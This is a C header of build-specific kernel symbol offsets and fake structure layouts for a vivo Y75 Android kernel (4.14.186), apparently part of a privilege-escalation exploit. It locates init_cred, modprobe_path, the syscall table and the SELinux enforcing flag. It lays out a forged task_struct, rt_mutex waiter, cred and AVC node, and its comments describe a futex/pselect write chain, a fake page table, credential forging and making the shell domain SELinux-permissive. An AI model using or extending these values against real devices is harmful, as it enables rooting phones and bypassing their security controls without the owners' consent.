/* Generated from /home/loq/y75_diag/symbols/offsets_389.json (vmlinux_389.elf, PD2150F_EX_A_38.21.9). NO PD2156 values. */
#ifndef TARGET_H
#define TARGET_H

#define BUILD_VARIANT_LABEL "vivo_Y75_V2117_mt6781_4.14.186_38.21.9"
#define GUARD_KERNEL_RELEASE "4.14.186-gc22a764f2-dirty"
#define GUARD_BUILD_SUBSTR "19:59:24 CST 2026" /* from vmlinux_389.elf UTS: #1 SMP PREEMPT Tue Sep 1 19:59:24 CST 2026 */

#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL
#define MEMSTART_ADDR_OFF 0x19170c0ULL /* memstart_addr@0xffffff80099970c0 (nm -n vmlinux_389.elf) */
#define MEMSTART_ADDR (KIMAGE_TEXT_BASE + MEMSTART_ADDR_OFF)
/* security_hook_heads@0xffffff8009997730 (nm) + 0x80 capable list head, proven by
 * security_capable@0xffffff8008490744 and security_capable_noaudit@0xffffff80084907b8
 * (adrp 0x9997000 + add #0x7b0; empty circular list -> mov w0,wzr). */
#define SECURITY_HOOK_HEADS_OFF 0x1917730ULL
#define SECURITY_HOOK_CAPABLE_HEAD_OFF 0x19177b0ULL
#define SECURITY_HOOK_CAPABLE_HEAD (KIMAGE_TEXT_BASE + SECURITY_HOOK_CAPABLE_HEAD_OFF)
/* init_uts_ns@0xffffff800a43af38 (nm); kref u32 at +0, new_utsname.name at +4,
 * nodename[65] at +0x45 (ELF bytes: "Linux"@+4, "(none)"@+0x45, release@+0x86). */
#define INIT_UTS_NS_OFF 0x23baf38ULL
#define INIT_UTS_NS_IMAGE (KIMAGE_TEXT_BASE + INIT_UTS_NS_OFF)
#define UTS_NODENAME_OFF 0x45ULL
#define UTS_NODENAME_IMAGE (INIT_UTS_NS_IMAGE + UTS_NODENAME_OFF)
#define P0_PAGE_OFFSET 0xffffffc000000000ULL
#define P0_PHYS_OFFSET 0x40000000ULL
#define P0_KERNEL_PHYS_LOAD 0x40080000ULL
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffffffc0000000ULL
#define PSELECT_WAITER_WORD_SHIFT 6 /* empirically exercised: Gate 6b run3 pselect write chain installed fake PGD with shift 6 */

#define INIT_TASK_OFF 0x23bbdc0ULL
#define INIT_CRED_OFF 0x23cc3b0ULL /* init_task.cred reloc addend 0xffffff800a44c3b0 */
#define INIT_MM_OFF 0x2433d68ULL
#define SELINUX_STATE_OFF 0x1918318ULL
#define MODPROBE_PATH_OFF 0x23cc9a0ULL
#define SYS_CALL_TABLE_OFF 0x1212000ULL
#define ASHMEM_MISC_OFF 0x254bf50ULL
#define ASHMEM_MISC_FOPS_OFF 0x254bf60ULL
#define ASHMEM_FOPS_OFF 0x136d550ULL
#define ASHMEM_IOCTL_OFF 0xcf54bcULL
#define ASHMEM_COMPAT_IOCTL_OFF 0xcf5b80ULL
#define ASHMEM_MMAP_OFF 0xcf5bccULL
#define ASHMEM_OPEN_OFF 0xcf5d38ULL
#define ASHMEM_RELEASE_OFF 0xcf5dccULL
#define GENERIC_FILE_SPLICE_READ_OFF 0x260e7cULL
#define CONFIGFS_READ_BIN_FILE_OFF 0x2cb76cULL
#define CONFIGFS_WRITE_BIN_FILE_OFF 0x2cb8ecULL
#define KMALLOC_CACHES_OFF 0x1917200ULL
#define FUTEX_LOCK_PI_OFF 0x1102a4ULL
#define FAIR_SCHED_CLASS_OFF 0x121dce0ULL

#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_MM (KIMAGE_TEXT_BASE + INIT_MM_OFF)
#define SELINUX_STATE (KIMAGE_TEXT_BASE + SELINUX_STATE_OFF)
#define MODPROBE_PATH (KIMAGE_TEXT_BASE + MODPROBE_PATH_OFF)
#define SYS_CALL_TABLE (KIMAGE_TEXT_BASE + SYS_CALL_TABLE_OFF)
#define ASHMEM_MISC (KIMAGE_TEXT_BASE + ASHMEM_MISC_OFF)
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define GENERIC_FILE_SPLICE_READ (KIMAGE_TEXT_BASE + GENERIC_FILE_SPLICE_READ_OFF)
#define CONFIGFS_READ_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_READ_BIN_FILE_OFF)
#define CONFIGFS_WRITE_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_WRITE_BIN_FILE_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define FUTEX_LOCK_PI (KIMAGE_TEXT_BASE + FUTEX_LOCK_PI_OFF)
#define FAIR_SCHED_CLASS (KIMAGE_TEXT_BASE + FAIR_SCHED_CLASS_OFF)

#define SELINUX_ENFORCING_OFF 0x1918319ULL /* selinux_state.enforcing image offset = VA 0xffffff8009998319 - _text */
#define SELINUX_ENFORCING_VA (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)

#define PERF_STATIC_ENTRY_PAGE 0x0ULL
/* sys_getpid@0xffffff80080d3b58 (nm -n vmlinux_389.elf) offset 0x53b58 from _text => same 2MB page as entry (0xffffff8008000000). No distinct second candidate derived. */
#define PERF_STATIC_GETPID_PAGE 0x0ULL /* same as entry page on this build; second candidate removed */

#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define FOPS_TABLE_OFF FOPS_OFF
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

#define FAKE_TASK_STATE_OFF 0x68ULL
#define FAKE_TASK_USAGE_OFF 0x78ULL
#define FAKE_TASK_ON_RQ_OFF 0xb4ULL
#define FAKE_TASK_PRIO_OFF 0xbcULL
#define FAKE_TASK_NORMAL_PRIO_OFF 0xc4ULL
#define FAKE_TASK_SCHED_CLASS_OFF 0xd0ULL
#define FAKE_TASK_TASK_GROUP_OFF 0x378ULL
/* task_struct cred pointers: commit_creds loads old real_cred from
 * [task+0x808], BUG_ON-compares [task+0x640] (cred), and init_task
 * relocates both +0x640 and +0x808 to init_cred in offsets_389.json. */
#define FAKE_TASK_CRED_OFF 0x640ULL
#define FAKE_TASK_REAL_CRED_OFF 0x808ULL
#define FAKE_TASK_COMM_OFF 0x7d8ULL
#define FAKE_TASK_PI_LOCK_OFF 0x8bcULL
#define FAKE_TASK_PI_WAITERS_OFF 0x8c8ULL
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8d8ULL
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8e0ULL
#define FAKE_TASK_STATE (0)

#define FAKE_WAITER_TREE_ENTRY_OFF 0x0ULL
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x18ULL
#define FAKE_WAITER_TASK_OFF 0x30ULL
#define FAKE_WAITER_LOCK_OFF 0x38ULL
#define FAKE_WAITER_TREE_PRIO_OFF 0x40ULL
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40ULL
#define FAKE_WAITER_PRIO_OFF 0x40ULL
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x48ULL
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48ULL
#define FAKE_WAITER_DEADLINE_OFF 0x48ULL
#define RT_MUTEX_WAITER_SIZE 0x50ULL /* proven by futex_lock_pi frame math */
/* wake_state/ww_ctx NOT PRESENT on this build (frame proof in offsets_389.json). Keep writes only under write-stage flag. */
#define FAKE_WAITER_WAKE_STATE_OFF 0x58ULL /* PD2156 compat name; DO NOT USE on Y75 RO */
#define FAKE_WAITER_WW_CTX_OFF 0x60ULL /* PD2156 compat name; DO NOT USE on Y75 RO */

#define MM_PGD_OFF 0x48ULL
#define MM_STRUCT_SZ 0x370ULL
/* Page-cred layout (fake cred in the controlled page).
 * Provenance: cred field offsets from cap_capable@0xffffff800848f0c4
 * (euid +0x14, cap_effective +0x38, user_ns +0x88); init_cred raw image
 * from symbols/vmlinux_389.elf (0xb0 bytes, security +0x78) with
 * relocations at +0x80/+0x88/+0x90/+0x98. The +0x98 pointer is an extra
 * field on this build (not proven to be ucounts); it is copied by value.
 * Offsets are from the controlled page base (not payload offset): the page
 * can map payload offset 0 (kmalloc-4k skb head), 0xEC0 (first order3 frag),
 * 0x8EC0 or 0x9000 (second skb frag). put_fake_cred() copies both objects to
 * all four mapped offsets; 0x4C0..0x5C0 stays clear of all copied fields. */
#define FAKE_CRED_OFF 0x4C0ULL
#define FAKE_SEC_OFF 0x580ULL
#define SELINUX_SS_OFF 0x28186c8ULL /* selinux_ss .bss object: selinux_ss_init 0x84adc48 adrp x20,0xa898000; add x20,x20,#0x6c8; str x20,[x19] with x19=selinux_state+0x18 (selinux_init 0x9a65264 add x0,x8,#0x16, x8=selinux_state+2) */
#define PERM_MAP_OFF 0x1d0ULL   /* selinux_ss+0x1d0 = policydb.permissive_map (security_compute_av 0x84aebe4 add x0,x28,#0x1d0) */
#define PERM_NODE_OFF 0x4000ULL /* fake ebitmap_node in the payload */
#define PERM_NODES 16          /* node k covers [k*384,(k+1)*384); 16 nodes cover types 0..6143.
                                * shell domain type parsed as 1406 from precompiled_sepolicy
                                * (node 3, maps index 3 bit 62); chain covers it either way.
                                * 2175/2178 from avcleak are SIDs, NOT type indices. */
#define DIE_CHAIN_OFF 0x2638b28ULL /* die_chain from register_die_notifier (head at +8); fixed from 0x2637b28 by nm 0xffffff800a6b8b28 */
#define AVC_CACHE_THRESHOLD_OFF 0x28121f0ULL /* selinux_avc_init: x20=0xa8921f0; str w8(512),[x20] */
#define AVC_SLOT0_OFF (AVC_CACHE_THRESHOLD_OFF + 8ULL) /* selinux_avc+8 = avc_cache.slots[0]; hash & 0x1ff */
#define AVC_NODE_OFF 0x4800ULL /* fake avc_node in payload (free: 0x4400..0x5EC0) */
#define AVC_NODE_LIST_OFF 0x28ULL /* avc_node.list (avc_lookup: sub x0,x8,#0x28) */
#define AVC_NODE_ALLOWED_OFF 0x0cULL /* ae.avd.allowed (ae at 0, avd at 0xc) */
#define AVC_NODE_FLAGS_OFF 0x1cULL /* ae.avd.flags; AVD_FLAGS_PERMISSIVE=1 (orr w8,w8,#1) */
#define AVC_NODE_AUDITDENY_OFF 0x14ULL
#define BOOTID_DATA_SLOT 0xffffff800a4f7ac0ULL /* ctl_table.boot_id.data (reloc addend = sysctl_bootid) */
#define SYSCTL_BOOTID_VA 0xffffff800a8be458ULL /* boot_id UUID source buffer */
#define INIT_USER_OFF 0x23cad48ULL
#define INIT_USER_NS_OFF 0x23cab90ULL
#define INIT_GROUPS_OFF 0x23cc3a8ULL
#define INIT_CRED_P98_OFF 0x241bfd8ULL /* relocated pointer at init_cred+0x98 */

#define FOPS_OWNER_OFF 0x0
#define FOPS_LLSEEK_OFF 0x8
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_UNLOCKED_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x60
#define FOPS_RELEASE_OFF 0x70
#define FOPS_SPLICE_READ_OFF 0xb8
#define FOPS_SHOW_FDINFO_OFF 0xd0
#define FOPS_IOCTL_OFF FOPS_UNLOCKED_IOCTL_OFF
#define MISCDEVICE_FOPS_OFF 0x10 /* .rela.dyn proof: ashmem_misc+0x10 -> ashmem_fops */

/* Slide/write-stage anchors resolved from vmlinux_389.elf (nm -n), Y75 38.21.9.
 * Not used by the RO/leak-only path (perf slide), required to compile the skeleton. */
#define SLIDE_LOGGERS_0_1_IMAGE 0xffffff800a4313f8ULL /* loggers (nfnetlink_log) */
#define SLIDE_NFULNL_LOGGER_IMAGE SLIDE_LOGGERS_0_1_IMAGE /* PD2156 aliased these; semantics TODO at write stage */
#define SLIDE_SYSCTL_BOOTID_IMAGE 0xffffff800a8be458ULL /* sysctl_bootid */
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE SLIDE_SYSCTL_BOOTID_IMAGE /* TODO(write stage): PD2156 used a +0x18 alias; verify */
#define SLIDE_INIT_TASK_IMAGE INIT_TASK
#define SLIDE_ROOT_TASK_GROUP_IMAGE 0xffffff800a6bac40ULL /* root_task_group */
#define SLIDE_LEAKED_IMAGE_OFF 0x16c12d3ULL /* &"boot_id" string VA 0xffffff80097412d3 (file 0x16c1513 in LOAD0). No .rela.dyn ref found; unused in leak-only mode; verify at write stage. */
#define ROOT_TASK_GROUP_OFF 0x263ac40ULL /* root_task_group - _text */
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)

#define SELINUX_KERNEL_SID 1
#define KSNITCH_FUTEX_HASHSIZE 2048
#define KSNITCH_MM_STRIDE_A 0x370
#define KSNITCH_MM_STRIDE_B 0x380
#endif
